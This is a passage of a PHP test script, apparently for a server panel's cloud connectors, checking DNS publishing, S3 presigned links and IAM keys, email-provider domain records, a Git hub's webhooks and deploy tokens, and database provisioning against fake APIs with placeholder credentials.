    ($sr->toolbarAction('create')->run)($api, [], ['type' => 'A', 'name' => 'api', 'data' => 'mozart', 'ttl' => 3600, 'priority' => null], ['dns_zone' => 'example.com']);
    $check((($api->sent('PATCH', '/domain/v2beta1/dns-zones/example.com/records')['json'] ?? [])['changes'][0]['add']['records'][0] ?? null) === ['name' => 'api', 'type' => 'A', 'data' => '203.0.113.10', 'ttl' => 3600], 'Scaleway DNS: a record added as a change');


    echo "--- S3: presigned links, folders, keys for one bucket\n";
    $signer = new Cipi\Connectors\Aws\Signer('AKIAIOSFODNN7EXAMPLE', 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY');
    $url = $signer->presign('GET', 'https://examplebucket.s3.amazonaws.com/test.txt', 'us-east-1', 86400, 's3', new DateTimeImmutable('2013-05-24T00:00:00Z'));
    $check(str_ends_with($url, 'X-Amz-Signature=aeeed9bbccd4d02ee5c0109b86d86835f995330da4c265957d157751f604d404'), 'a presigned link signs as AWS\'s own example');
    final class FakeS3 extends Cipi\Connectors\S3\S3Client
    {
        public array $calls = [];
        public array $answers = [];
        protected function call(string $method, string $url, string $body = '', array $headers = [], ?string $region = null): string
        {
            $this->calls[] = [$method, $url, $body, $headers, $region];
            foreach ($this->answers as $pattern => $answer) { if (preg_match($pattern, $method.' '.$url)) { return $answer; } }
            return '';
        }
    }
    $s3 = new FakeS3($signer, 'https://s3.{region}.wasabisys.com', 'eu-central-1');
    $check($s3->url('media', 'a b/c.jpg', [], 'eu-west-1') === 'https://media.s3.eu-west-1.wasabisys.com/a%20b/c.jpg' && $s3->url('my.site', 'x') === 'https://s3.eu-central-1.wasabisys.com/my.site/x', 'objects by virtual host, path style for a bucket with a dot');
    $s3->answers = ['#GET .*list-type=2#' => '<ListBucketResult><Prefix>docs/</Prefix><CommonPrefixes><Prefix>docs/old/</Prefix></CommonPrefixes><Contents><Key>docs/</Key><Size>0</Size></Contents><Contents><Key>docs/a.pdf</Key><Size>2048</Size><LastModified>2026-11-01T10:00:00Z</LastModified></Contents><IsTruncated>false</IsTruncated></ListBucketResult>'];
    $wasabi = Connectors::make('wasabi');
    $objects = $wasabi->section('objects');
    $account = new Cipi\Connectors\S3\S3Account($s3);
    $rows = ($objects->list)($account, ['bucket' => 'media', 'region' => 'eu-west-1', 'prefix' => 'docs/']);
    $check(array_column($rows, 'kind') === ['up', 'folder', 'file'] && $rows[1]['name'] === 'old/' && $rows[2]['size'] === '2.0 KB' && str_contains($s3->calls[0][1], 'prefix=docs%2F'), 'a folder: up, its subfolders, its files (not itself), sizes readable');
    $open = $objects->action('open');
    $check($open->appliesTo($rows[1]) && ! $open->appliesTo($rows[2]) && ($open->scope)($rows[1]) === ['bucket' => 'media', 'region' => 'eu-west-1', 'prefix' => 'docs/old/'] && ($open->scope)($rows[0])['prefix'] === '', 'opening a folder keeps bucket and region; .. goes up');
    $link = ($objects->action('link')->run)($account, $rows[2], ['hours' => 2], ['bucket' => 'media', 'region' => 'eu-west-1']);
    $check(str_contains((string) $link->data, 'media.s3.eu-west-1.wasabisys.com/docs/a.pdf?') && str_contains((string) $link->data, 'X-Amz-Expires=7200'), 'a link that expires in two hours');
    $browse = Connectors::make('digitalocean')->section('spaces')->action('browse');
    $check(($browse->scope)(['Name' => 'uploads', '_region' => 'nyc3']) === ['bucket' => 'uploads', 'region' => 'nyc3', 'prefix' => ''] && (Connectors::make('aws')->section('s3')->action('browse')->scope)(['Name' => 'logs', 'BucketRegion' => 'eu-south-1'])['region'] === 'eu-south-1', 'browsing a bucket goes to its region: a Space in nyc3, an S3 bucket in Milan');
    $check(Cipi\Connectors\S3\S3Sections::origins("https://app.example.com/\n*") === ['https://app.example.com', '*'] && str_contains((string) $threw(fn () => Cipi\Connectors\S3\S3Sections::origins('app.example.com/path')), 'not a site'), 'CORS sites: origins only, with https://');
    final class FakeIam extends Cipi\Connectors\S3\Iam
    {
        public array $bodies = [];
        protected function call(string $body): string
        {
            parse_str($body, $q);
            $this->bodies[] = $q;
            return match ($q['Action']) {
                'CreateAccessKey' => '<CreateAccessKeyResponse><CreateAccessKeyResult><AccessKey><AccessKeyId>AKIAAPP</AccessKeyId><SecretAccessKey>s3cr3t</SecretAccessKey></AccessKey></CreateAccessKeyResult></CreateAccessKeyResponse>',
                default => '<R/>',
            };
        }
    }
    $iam = new FakeIam($signer);
    $key = $iam->createAppKey('media');
    $policy = json_decode((string) ($iam->bodies[1]['PolicyDocument'] ?? ''), true);
    $check($iam->bodies[0]['Action'] === 'CreateUser' && $iam->bodies[0]['Path'] === '/cipi/' && str_starts_with($key['user'], 'cipi-media-') && $key['access_key_id'] === 'AKIAAPP' && $key['secret_access_key'] === 's3cr3t', 'a key for an app: an IAM user under /cipi/, then its key');
    $check(($policy['Statement'][0]['Resource'] ?? '') === 'arn:aws:s3:::media' && ($policy['Statement'][1]['Resource'] ?? '') === 'arn:aws:s3:::media/*' && in_array('s3:PutObject', $policy['Statement'][1]['Action'], true) && ! in_array('s3:PutObject', Cipi\Connectors\S3\Iam::policy('media', true)['Statement'][1]['Action'], true), 'its policy opens that bucket only; read-only cannot write');
    $check(Cipi\Connectors\S3\Iam::bucketOf('cipi-media-abc123') === 'media' && str_contains((string) $threw(fn () => $iam->deleteUser('admin')), 'Only the keys the panel made'), 'the panel removes only the users it made');

    echo "--- DNS published on Cloudflare\n";
    $cfApi = new FakeApi([
        'GET /zones' => fn ($o) => ($o['query']['name'] ?? '') === 'example.com' ? ['result' => [['id' => 'z1', 'name' => 'example.com', 'name_servers' => ['ada.ns.cloudflare.com', 'bob.ns.cloudflare.com']]]] : ['result' => []],
        'GET /zones/z1/dns_records' => fn ($o) => match ($o['query']['name'] ?? '') {
            'pm-bounces.example.com' => ['result' => [['type' => 'CNAME', 'content' => 'other.example.net']]],
            '_dmarc.example.com' => ['result' => [['type' => 'TXT', 'content' => '"v=DMARC1; p=reject"']]],
            '20261101pm._domainkey.example.com' => ['result' => [['type' => 'TXT', 'content' => '"k=rsa; p=MIGf"']]],
            default => ['result' => []],
        },
    ]);
    Cipi\Connectors\DnsPublisher::$clientsUsing = fn () => [$cfApi];
    $summary = Cipi\Connectors\DnsPublisher::publish('mg.example.com', [
        ['type' => 'TXT', 'name' => '20261101pm._domainkey.example.com', 'content' => 'k=rsa; p=MIGf'],
        ['type' => 'CNAME', 'name' => 'pm-bounces.example.com', 'content' => 'pm.mtasv.net'],
        ['type' => 'MX', 'name' => 'mg.example.com', 'content' => 'mxa.eu.mailgun.org', 'priority' => 10],
    ]);
    $created = $cfApi->sent('POST', '/zones/z1/dns_records')['json'] ?? [];
    $check(str_contains($summary, '= TXT') && str_contains($summary, '! CNAME pm-bounces.example.com') && str_contains($summary, '+ MX mg.example.com') && $created === ['type' => 'MX', 'name' => 'mg.example.com', 'content' => 'mxa.eu.mailgun.org', 'ttl' => 1, 'priority' => 10], 'found the zone of a subdomain; kept a record already there, reported a CNAME pointing elsewhere, added the MX');
    $before = count($cfApi->calls);
    $check(str_contains(Cipi\Connectors\DnsPublisher::publish('example.com', [['type' => 'TXT', 'name' => '_dmarc.example.com', 'content' => 'v=DMARC1; p=none']]), '= TXT _dmarc.example.com — there is a policy already') && ! in_array('POST', array_column(array_slice($cfApi->calls, $before), 0), true), 'a DMARC policy that is there is kept: never a second one');
    $check(Cipi\Connectors\DnsPublisher::cloudflareNameservers('example.com') === ['ada.ns.cloudflare.com', 'bob.ns.cloudflare.com'] && Cipi\Connectors\DnsPublisher::cloudflareNameservers('other.org') === null, 'a registrar can point a domain to its Cloudflare zone\'s nameservers');
    $check(str_contains((string) $threw(fn () => Cipi\Connectors\DnsPublisher::publish('other.org', [['type' => 'TXT', 'name' => 'other.org', 'content' => 'x']])), "Add these records at its DNS:\nTXT"), 'no zone of the panel: the records to add by hand');
    $check(Cipi\Connectors\DnsPublisher::fqdn('send', 'example.com') === 'send.example.com' && Cipi\Connectors\DnsPublisher::fqdn('@', 'example.com') === 'example.com' && Cipi\Connectors\DnsPublisher::fqdn('a.example.com.', 'example.com') === 'a.example.com', 'record names made whole');

    echo "--- Email: Postmark, Mailgun, Resend, Brevo, SES\n";
    $pm = Cipi\Connectors\Connectors\Postmark::records(['Name' => 'example.com', 'DKIMHost' => 'old._domainkey', 'DKIMTextValue' => 'k=rsa; p=OLD', 'DKIMPendingHost' => '20261101pm._domainkey', 'DKIMPendingTextValue' => 'k=rsa; p=NEW', 'ReturnPathDomain' => 'pm-bounces.example.com', 'ReturnPathDomainCNAMEValue' => 'pm.mtasv.net']);
    $check($pm === [['type' => 'TXT', 'name' => '20261101pm._domainkey.example.com', 'content' => 'k=rsa; p=NEW'], ['type' => 'CNAME', 'name' => 'pm-bounces.example.com', 'content' => 'pm.mtasv.net']], 'Postmark: the pending DKIM while it rotates, and the Return-Path');
    $mg = Cipi\Connectors\Connectors\Mailgun::records('mg.example.com', ['sending_dns_records' => [['record_type' => 'TXT', 'name' => 'mg.example.com', 'value' => 'v=spf1 include:mailgun.org ~all'], ['record_type' => 'CNAME', 'name' => 'email.mg.example.com', 'value' => 'eu.mailgun.org']], 'receiving_dns_records' => [['record_type' => 'MX', 'value' => 'mxa.eu.mailgun.org', 'priority' => '10']]]);
    $check(count($mg) === 3 && $mg[2] === ['type' => 'MX', 'name' => 'mg.example.com', 'content' => 'mxa.eu.mailgun.org', 'priority' => 10], 'Mailgun: SPF, tracking CNAME and the MX that receive');
    $api = new FakeApi(['POST /v4/domains' => ['sending_dns_records' => []]]);
    ($b = Connectors::make('mailgun')->section('domains')->toolbarAction('create')->run)($api, [], ['name' => 'MG.Example.com', 'dkim_key_size' => '2048'], []);
    $check(($api->sent('POST', '/v4/domains')['form_params'] ?? null) === ['name' => 'mg.example.com', 'dkim_key_size' => '2048'], 'Mailgun: a new domain is a form, as its API wants');
    $rs = Cipi\Connectors\Connectors\Resend::records(['name' => 'example.com', 'records' => [['record' => 'SPF', 'name' => 'send', 'type' => 'MX', 'value' => 'feedback-smtp.eu-west-1.amazonses.com', 'priority' => 10], ['record' => 'DKIM', 'name' => 'resend._domainkey', 'type' => 'TXT', 'value' => 'p=MIGf']]]);
    $check($rs[0]['name'] === 'send.example.com' && $rs[0]['priority'] === 10 && $rs[1]['name'] === 'resend._domainkey.example.com', 'Resend: its relative names made whole');
    $brevo = Connectors::make('brevo');
    $brDns = ['dns_records' => ['dkim_record' => ['type' => 'TXT', 'host_name' => 'mail._domainkey', 'value' => 'k=rsa;p=MIGf', 'status' => false], 'brevo_code' => ['type' => 'TXT', 'host_name' => '@', 'value' => 'brevo-code:abc', 'status' => true], 'dmarc_record' => ['type' => 'TXT', 'host_name' => '_dmarc', 'value' => 'v=DMARC1; p=none', 'status' => false]]];
    $br = Cipi\Connectors\Connectors\Brevo::records('example.com', $brDns);
    $check($br === [['type' => 'TXT', 'name' => 'mail._domainkey.example.com', 'content' => 'k=rsa;p=MIGf'], ['type' => 'TXT', 'name' => 'example.com', 'content' => 'brevo-code:abc'], ['type' => 'TXT', 'name' => '_dmarc.example.com', 'content' => 'v=DMARC1; p=none']]
        && Cipi\Connectors\Connectors\Brevo::records('example.com', ['dns_records' => ['dkim1Record' => ['type' => 'CNAME', 'host_name' => 'brevo1._domainkey', 'value' => 'b1.example-com.dkim.brevo.com'], 'dkim2Record' => null]]) === [['type' => 'CNAME', 'name' => 'brevo1._domainkey.example.com', 'content' => 'b1.example-com.dkim.brevo.com']], 'Brevo: its code, DKIM and DMARC with whole names, the DKIM as a TXT or as CNAMEs');
    $api = new FakeApi([
        'GET /account' => ['email' => 'ada@example.com', 'companyName' => 'Acme', 'plan' => [['type' => 'sms', 'credits' => 5], ['type' => 'free', 'credits' => 300]], 'relay' => ['enabled' => true, 'data' => ['userName' => '7a1b2c001@smtp-brevo.com', 'relay' => 'smtp-relay.brevo.com', 'port' => 587]]],
        'POST /senders/domains' => ['id' => 5, 'domain_name' => 'example.com'] + $brDns,
        'PUT /senders/domains/example.com/authenticate' => ['domain_name' => 'example.com', 'message' => 'Domain has been authenticated successfully.'],
        'PUT /senders/3/validate' => [],
        'DELETE /smtp/blockedContacts/ada%2Bx%40example.com' => [],
    ]);
    $check($brevo->verify($api) === 'ok · Acme · free', 'Brevo: the account by its company, and its email plan');
    $made = ($brevo->section('domains')->toolbarAction('create')->run)($api, [], ['name' => ' Example.COM '], []);
    $check(($api->sent('POST', '/senders/domains')['json'] ?? null) === ['name' => 'example.com'] && str_contains((string) $made->data, 'TXT    mail._domainkey.example.com'), 'Brevo: a new domain, and what to publish for it');
    $brRow = ['domain_name' => 'example.com', 'authenticated' => false];
    $env = (string) ($brevo->section('domains')->action('env')->run)($api, $brRow, [], [])->data;
    $check(str_contains($env, "MAIL_HOST=smtp-relay.brevo.com\nMAIL_PORT=587\nMAIL_USERNAME=7a1b2c001@smtp-brevo.com\nMAIL_PASSWORD=\nMAIL_FROM_ADDRESS=hello@example.com") && str_contains($env, 'Generate a new SMTP key') && ! str_contains($env, 'not active'), 'Brevo: the .env of an app, with the login of the account; the SMTP key is made at Brevo, and it says where');
    $check(($brevo->section('domains')->action('authenticate')->run)($api, $brRow, [], []) === 'Domain has been authenticated successfully.' && ! isset($api->sent('PUT', '/senders/domains/example.com/authenticate')['json']) && ! $brevo->section('domains')->action('authenticate')->appliesTo(['authenticated' => true] + $brRow), 'Brevo: authenticate, with no body, while the domain is not');
    ($brevo->section('senders')->action('confirm')->run)($api, ['id' => 3, 'email' => 'hi@example.com', 'active' => false], ['otp' => '012345'], []);
    $check(($api->sent('PUT', '/senders/3/validate')['json'] ?? null) === ['otp' => 12345] && ! $brevo->section('senders')->action('confirm')->appliesTo(['active' => true]), 'Brevo: a sender is confirmed with the code it was mailed');
    ($brevo->section('blocked')->action('unblock')->run)($api, ['email' => 'ada+x@example.com'], [], []);
    $check($api->sent('DELETE', '/smtp/blockedContacts/ada%2Bx%40example.com') !== null, 'Brevo: an address off the blocked list');
    $api = new FakeApi([
        'GET /smtp/blockedContacts' => fn ($o) => ['count' => 101, 'contacts' => ($o['query']['offset'] ?? 0) === 0 ? array_fill(0, 100, ['email' => 'a@example.com', 'reason' => ['code' => 'hardBounce'], 'blockedAt' => '2026-12-01T12:30:00Z']) : [['email' => 'b@example.com', 'reason' => ['code' => 'adminBlocked']]]],
        'GET /smtp/statistics/events' => ['events' => [['email' => 'a@example.com', 'date' => '2026-12-01T12:30:00Z', 'subject' => 'Hi', 'messageId' => '<1@x>', 'event' => 'deferred', 'reason' => 'timeout', 'from' => 'hi@example.com', 'tag' => '']]],
    ]);
    $rows = ($brevo->section('blocked')->list)($api, []);
    $check(count($rows) === 101 && $render($brevo->section('blocked'), $rows)[100]['reason.code'] === 'adminBlocked', 'Brevo: the blocked addresses, every page of them');
    $rows = ($brevo->section('log')->list)($api, ['event' => 'deferred']);
    $check(($api->sent('GET', '/smtp/statistics/events')['query'] ?? null) === ['days' => 7, 'limit' => 500, 'sort' => 'desc', 'event' => 'deferred'] && $render($brevo->section('log'), $rows)[0]['email'] === 'a@example.com'
        && ($brevo->section('log')->action('details')->run)($api, $rows[0], [], [])->data['reason'] === 'timeout', 'Brevo: the log of a week, by event, with the reason');
    $ses = (new ReflectionMethod(Cipi\Connectors\Connectors\Aws::class, 'sesRecords'))->invoke(null, 'example.com', ['DkimAttributes' => ['Tokens' => ['t1', 't2', 't3']]]);
    $check(count($ses) === 3 && $ses[0] === ['type' => 'CNAME', 'name' => 't1._domainkey.example.com', 'content' => 't1.dkim.amazonses.com'], 'SES: three DKIM CNAMEs');
    $aws = Connectors::make('aws');
    $check($aws->section('ses')->action('publish-dns')->appliesTo(['IdentityType' => 'DOMAIN']) && ! $aws->section('ses')->action('publish-dns')->appliesTo(['IdentityType' => 'EMAIL_ADDRESS']), 'SES: a domain publishes its DNS, an address does not');

    echo "--- Code: Hub\n";
    $hub = Connectors::make('hub');
    $check(str_contains($threw(fn () => $hub->client(['url' => ' ', 'token' => 'hub_pat_x'])) ?? '', 'address of Hub is missing'), 'Hub: no address, no call');
    $base = fn (object $client): string => (string) (new ReflectionProperty(Cipi\Connectors\ApiClient::class, 'baseUrl'))->getValue($client);
    $check($base($hub->client(['url' => 'hub.example.com/', 'token' => 'hub_pat_x'])) === 'https://hub.example.com/api/v1', 'Hub: the address as the person types it, its API under /api/v1');
    $repos = [
        ['full_name' => 'acme/shop.api', 'project' => 'acme', 'name' => 'shop.api', 'description' => null, 'default_branch' => 'main', 'pushed_at' => '2026-12-01T10:00:00Z', 'clone_url' => 'https://hub.example.com/git/acme/shop.api.git', 'html_url' => 'https://hub.example.com/acme/shop.api', 'role' => 'owner', 'can' => ['write' => true, 'manage' => true]],
        ['full_name' => 'acme/docs', 'project' => 'acme', 'name' => 'docs', 'description' => 'The docs', 'default_branch' => 'main', 'pushed_at' => null, 'clone_url' => 'https://hub.example.com/git/acme/docs.git', 'html_url' => 'https://hub.example.com/acme/docs', 'role' => 'reporter', 'can' => ['write' => false, 'manage' => false]],
    ];
    $api = new FakeApi([
        'GET /user' => ['data' => ['name' => 'Ada', 'email' => 'ada@example.com']],
        'GET /repositories' => ['data' => $repos],
        'GET /projects' => ['data' => [['slug' => 'acme', 'name' => 'Acme', 'description' => null, 'role' => 'owner', 'repositories_count' => 2, 'html_url' => 'https://hub.example.com/acme']]],
        'GET /repositories/acme/shop.api/branches' => ['data' => [['name' => 'main', 'commit' => str_repeat('a', 40), 'default' => true], ['name' => 'next', 'commit' => str_repeat('b', 40), 'default' => false]]],
        'GET /repositories/acme/shop.api/pipelines' => ['data' => [['number' => 7, 'status' => 'failed', 'trigger' => 'push', 'ref' => 'main', 'ref_type' => 'branch', 'commit' => str_repeat('a', 40), 'subject' => 'Fix the cart', 'created_at' => '2026-12-01T10:00:00Z', 'finished_at' => null, 'html_url' => 'https://hub.example.com/acme/shop.api/pipelines/7']]],
        'GET /repositories/acme/shop.api/webhooks' => ['data' => [
            ['id' => 3, 'url' => 'https://webhooks.example.com/shop', 'created_by' => 'Ada', 'created_at' => '2026-12-01T10:00:00Z', 'delivered' => true, 'delivered_at' => '2026-12-01T10:00:00Z', 'status' => 200, 'error' => null],
            ['id' => 4, 'url' => 'https://old.example.com/cipi/webhook', 'created_by' => null, 'created_at' => '2026-12-01T10:00:00Z', 'delivered' => false, 'delivered_at' => '2026-12-01T10:00:00Z', 'status' => 404, 'error' => 'HTTP 404'],
            ['id' => 5, 'url' => 'https://new.example.com/x', 'created_by' => 'Ada', 'created_at' => '2026-12-01T10:00:00Z', 'delivered' => null, 'delivered_at' => null, 'status' => null, 'error' => null]]],
        'POST /repositories/acme/shop.api/webhooks' => ['data' => ['id' => 6]],
        'POST /repositories/acme/shop.api/webhooks/3/ping' => ['data' => ['id' => 3, 'delivered' => true, 'status' => 200, 'error' => null]],
        'POST /repositories/acme/shop.api/webhooks/4/ping' => ['data' => ['id' => 4, 'delivered' => false, 'status' => 404, 'error' => 'HTTP 404']],
        'GET /repositories/acme/shop.api/deploy-tokens' => ['data' => [['id' => 9, 'name' => 'cipi:shop', 'created_by' => 'Ada', 'created_at' => '2026-12-01T10:00:00Z', 'last_used_at' => null]]],
        'POST /repositories/acme/shop.api/deploy-tokens' => ['data' => ['id' => 10, 'name' => 'by hand', 'token' => 'hub_dep_test']],
    ]);
    $check($hub->verify($api) === 'ok · Ada · 2 repositories', 'Hub: the account says who it is and how many repositories it reaches');
    $check(str_contains($threw(fn () => $hub->verify(new FakeApi(['GET /user' => ['login' => 'someone']]))) ?? '', 'not a Hub with its API'), 'Hub: another program that answers at the address is not taken for one');
    $rows = ($hub->section('repositories')->list)($api, []);
    $cells = $render($hub->section('repositories'), $rows);
    $check(count($rows) === 2 && $cells[0]['full_name'] === 'acme/shop.api' && $cells[1]['pushed_at'] === '' && $hub->section('repositories')->columns[0]->href($rows[0]) === 'https://hub.example.com/acme/shop.api', 'Hub: its repositories, each one a link to its page');
    $only = fn (array $row): array => array_values(array_map(fn ($a) => $a->key, array_filter($hub->section('repositories')->actions, fn ($a) => $a->appliesTo($row))));
    $check($only($rows[0]) === ['deploy', 'pipelines', 'webhooks', 'deploy-tokens', 'branches'] && $only($rows[1]) === ['deploy', 'pipelines', 'branches'], 'Hub: webhooks and deploy tokens for who manages the project only, as Hub itself does');
    $out = ($hub->section('repositories')->action('deploy')->run)($api, $rows[0], [], []);
    $check(str_starts_with((string) $out->data, "https://hub.example.com/git/acme/shop.api.git\n") && str_contains((string) $out->data, "sudo cipi app create --repository='https://hub.example.com/git/acme/shop.api.git' --branch='main'") && str_contains((string) $out->data, "sudo cipi git hub-url 'https://hub.example.com'\n"), 'Hub: what to paste in the panel or run on the server to deploy it');
    $out = ($hub->section('repositories')->action('branches')->run)($api, $rows[0], [], []);
    $check((string) $out->data === "aaaaaaaaaa  main  (default)\nbbbbbbbbbb  next", 'Hub: the branches, with their last commit');
    $check($render($hub->section('projects'), ($hub->section('projects')->list)($api, []))[0]['repositories_count'] === '2', 'Hub: the projects');
    $scope = ($hub->section('repositories')->action('webhooks')->scope)($rows[0]);
    $check($scope === ['repository' => 'acme/shop.api'], 'Hub: the lists of a repository open with its name');
    $cells = $render($hub->section('pipelines'), ($hub->section('pipelines')->list)($api, $scope));
    $check($cells[0]['number'] === '#7' && $cells[0]['subject'] === 'aaaaaaaa Fix the cart' && $hub->section('pipelines')->columns[1]->color(['status' => 'failed']) === 'red', 'Hub: the runs of a repository, a failed one in red');
    $webhooks = $hub->section('webhooks');
    $hooks = ($webhooks->list)($api, $scope);
    $check(array_column($render($webhooks, $hooks), 'delivered') === ['yes', 'no', ''] && $webhooks->columns[1]->color($hooks[0]) === 'green' && $webhooks->columns[1]->color($hooks[1]) === 'red' && $webhooks->columns[1]->color($hooks[2]) === 'zinc', 'Hub: how the last call of each webhook went');
    ($webhooks->toolbarAction('create')->run)($api, [], ['url' => 'https://webhooks.example.com/blog', 'secret' => '0123456789abcdef'], $scope);
    $check(($api->sent('POST', '/repositories/acme/shop.api/webhooks')['json'] ?? null) === ['url' => 'https://webhooks.example.com/blog', 'secret' => '0123456789abcdef'], 'Hub: a webhook added with its secret');
    $ping = fn (array $row) => ($webhooks->action('ping')->run)($api, $row, [], $scope);
    $check($ping($hooks[0]) === 'It answered.' && str_contains($threw(fn () => $ping($hooks[1])) ?? '', 'HTTP 404'), 'Hub: a test call says whether the address answered, and what it said when not');
    ($webhooks->action('delete')->run)($api, $hooks[1], [], $scope);
    $check($api->sent('DELETE', '/repositories/acme/shop.api/webhooks/4') !== null && $webhooks->action('delete')->danger, 'Hub: a webhook deleted, after a confirmation');
    $tokens = $hub->section('deploy-tokens');
    $check($render($tokens, ($tokens->list)($api, $scope))[0] === ['name' => 'cipi:shop', 'created_by' => 'Ada', 'created_at' => 'ago', 'last_used_at' => ''], 'Hub: the deploy tokens, one nobody used yet');
    $out = ($tokens->toolbarAction('create')->run)($api, [], ['name' => 'by hand'], $scope);
    $check(str_starts_with((string) $out->data, "hub_dep_test\n") && str_contains((string) $out->data, 'sudo cipi git hub-deploy-token <app> hub_dep_test'), 'Hub: a new deploy token is shown, once, with the command that gives it to an app');
    ($tokens->action('delete')->run)($api, ['id' => 9], [], $scope);
    $check($api->sent('DELETE', '/repositories/acme/shop.api/deploy-tokens/9') !== null && $tokens->action('delete')->danger, 'Hub: a deploy token deleted, after a confirmation');

    echo "--- Your own: Mario, IndieStats, Newsletter\n";
    $mario = Connectors::make('mario');
    $check(str_contains($threw(fn () => $mario->client(['url' => ' ', 'token' => 'x'])) ?? '', 'address of the Mario panel is missing') && $base($mario->client(['url' => 'db.example.com/', 'token' => 'x'])) === 'https://db.example.com/api', 'Mario: the address as the person types it, its API under /api; without one, no call');
    $task = fn (string $status, array $more = []) => $more + ['id' => 41, 'kind' => 'backup', 'database' => 'shop', 'status' => $status, 'step' => 'Dumping', 'message' => null, 'percent' => 12, 'created_at' => '2026-12-01T10:00:00Z'];
    $api = new FakeApi([
        'GET /databases' => ['data' => [
            ['name' => 'shop', 'kind' => 'database', 'size' => 1610612736, 'size_limit' => 1073741824, 'over_limit' => true, 'tables' => 48, 'access' => 'list', 'networks' => [['network' => '198.51.100.7', 'note' => 'Office'], '2001:db8::/48']],
            ['name' => 'blog', 'kind' => 'mirror', 'size' => 512, 'size_limit' => null, 'over_limit' => false, 'tables' => 9, 'access' => 'none', 'networks' => []],
            ['name' => 'open', 'kind' => 'database', 'size' => 0, 'size_limit' => null, 'over_limit' => false, 'tables' => 0, 'access' => 'any', 'networks' => []]]],
        'POST /databases/provision' => ['data' => ['database' => ['name' => 'cart'], 'connection' => ['host' => 'db.example.com', 'port' => 3306], 'env' => ['DB_CONNECTION' => 'mariadb', 'DB_HOST' => 'db.example.com', 'DB_PORT' => 3306, 'DB_DATABASE' => 'cart', 'DB_USERNAME' => 'cart', 'DB_PASSWORD' => 'made-by-mario']]],
        'GET /databases/shop/access' => ['data' => ['access' => 'list', 'networks' => [['network' => '198.51.100.7', 'note' => 'Office'], '2001:db8::/48'], 'users' => ['shop_app' => 'full'], 'panel_users' => []]],
        'GET /databases/blog/access' => ['data' => ['access' => 'none', 'networks' => [], 'users' => []]],
        'GET /databases/open/access' => ['data' => ['access' => 'any', 'networks' => [], 'users' => []]],
        'POST /databases/shop/backups' => ['task' => $task('pending')],
        'DELETE /databases/shop?backup=1' => ['task' => $task('running')],
        'GET /databases/shop/backups' => ['data' => [
            ['id' => 9, 'kind' => 'scheduled', 'size' => 2097152, 'local' => true, 'remote' => ['connection' => 'Backblaze'], 'pinned' => false, 'verified_at' => '2026-12-01T10:00:00Z', 'verify_error' => null, 'expires_at' => '2027-01-15T03:00:00Z', 'created_at' => '2026-12-01T03:00:00Z', 'note' => null],
            ['id' => 8, 'kind' => 'manual', 'size' => 2097152, 'local' => true, 'remote' => null, 'pinned' => true, 'verified_at' => null, 'verify_error' => 'Table orders is broken', 'expires_at' => null, 'created_at' => '2026-11-01T03:00:00Z', 'note' => 'Before 4.0'],
            ['id' => 7, 'kind' => 'manual', 'size' => 2097152, 'local' => true, 'remote' => null, 'pinned' => false, 'verified_at' => null, 'verify_error' => null, 'expires_at' => null, 'created_at' => '2026-10-01T03:00:00Z', 'note' => null]]],
        'POST /databases/shop/restore' => ['task' => $task('pending', ['id' => 42, 'kind' => 'restore'])],
        'GET /db-users' => ['data' => [
            ['name' => 'shop_app', 'require_tls' => true, 'locked' => false, 'all_databases' => null, 'databases' => ['shop' => 'full'], 'password_changed_at' => null],
            ['name' => 'root.ro', 'require_tls' => false, 'locked' => true, 'all_databases' => 'read', 'databases' => [], 'password_changed_at' => null]]],
        'GET /db-users/shop_app' => ['data' => ['name' => 'shop_app', 'databases' => ['shop' => 'full', 'blog' => 'read']]],
        'POST /db-users' => ['data' => ['name' => 'reports'], 'connection' => ['host' => 'db.example.com', 'port' => 3306, 'username' => 'reports', 'password' => 'made once', 'tls' => true]],
        'POST /db-users/shop_app/password' => ['data' => ['name' => 'shop_app'], 'connection' => ['host' => 'db.example.com', 'port' => 3306, 'username' => 'shop_app', 'password' => 'new-one', 'tls' => true]],
        'GET /tasks' => ['data' => [$task('running'), $task('failed', ['id' => 40, 'message' => 'No space left'])]],
        'GET /tasks/41' => ['data' => $task('running', ['log' => ['Dumping 48 tables', 'orders']])],
        'GET /tasks/40' => ['data' => $task('failed', ['message' => 'No space left'])],
        'GET /tasks/39' => ['data' => $task('completed', ['message' => 'Copied, 214 MB'])],
    ]);
    $check($mario->verify($api) === 'ok · 3 databases' && str_contains($threw(fn () => $mario->verify(new FakeApi(['GET /databases' => ['login' => 'someone']]))) ?? '', 'not a Mario panel'), 'Mario: how many databases the token reaches; another program is not taken for one');
    $databases = $mario->section('databases');
    $rows = ($databases->list)($api, []);
    $cells = $render($databases, $rows);
    $check($cells[0]['size'] === '1.5 GB / 1.0 GB · full' && array_column($cells, 'access') === ['198.51.100.7, 2001:db8::/48', 'its own server only', 'any address'] && $databases->columns[1]->color($rows[1]) === 'blue', 'Mario: each database with its size, its limit and who may reach it');
    $out = ($databases->toolbarAction('provision')->run)($api, [], ['name' => 'cart', 'address' => 'Mozart', 'scope' => 'full', 'max_mb' => 512, 'require_tls' => true, 'backups' => true], []);
    $check(($api->sent('POST', '/databases/provision')['json'] ?? null) === ['name' => 'cart', 'access' => 'list', 'networks' => [['network' => '203.0.113.10', 'note' => 'mozart']], 'user' => ['scope' => 'full', 'require_tls' => true], 'backups' => true, 'size_limit' => 536870912], 'Mario: a database and its user in one call, open to a server of the panel by its name');
    $check(str_starts_with((string) $out->data, "DB_CONNECTION=mariadb\nDB_HOST=db.example.com\nDB_PORT=3306\nDB_DATABASE=cart\nDB_USERNAME=cart\nDB_PASSWORD=made-by-mario\n") && str_contains((string) $out->data, 'shown once'), 'Mario: the .env of the app, shown once');
    $alone = new FakeApi(['POST /databases/provision' => ['data' => ['env' => ['DB_HOST' => '127.0.0.1']]]]);
    ($databases->toolbarAction('provision')->run)($alone, [], ['name' => 'cart', 'address' => null, 'scope' => 'read', 'max_mb' => null, 'require_tls' => false, 'backups' => false], []);
    $check(($alone->sent('POST', '/databases/provision')['json'] ?? null) === ['name' => 'cart', 'access' => 'none', 'networks' => [], 'user' => ['scope' => 'read', 'require_tls' => false], 'backups' => false], 'Mario: with no server named, the database is open to nobody outside');
    $out = ($databases->action('allow')->run)($api, $rows[0], ['address' => 'mozart'], []);
    $check($out === '203.0.113.10 is let in.' && ($api->sent('PUT', '/databases/shop/access')['json'] ?? null) === ['access' => 'list', 'networks' => [['network' => '198.51.100.7', 'note' => 'Office'], '2001:db8::/48', ['network' => '203.0.113.10', 'note' => 'mozart']]], 'Mario: a server let in, the addresses of before kept with their notes');
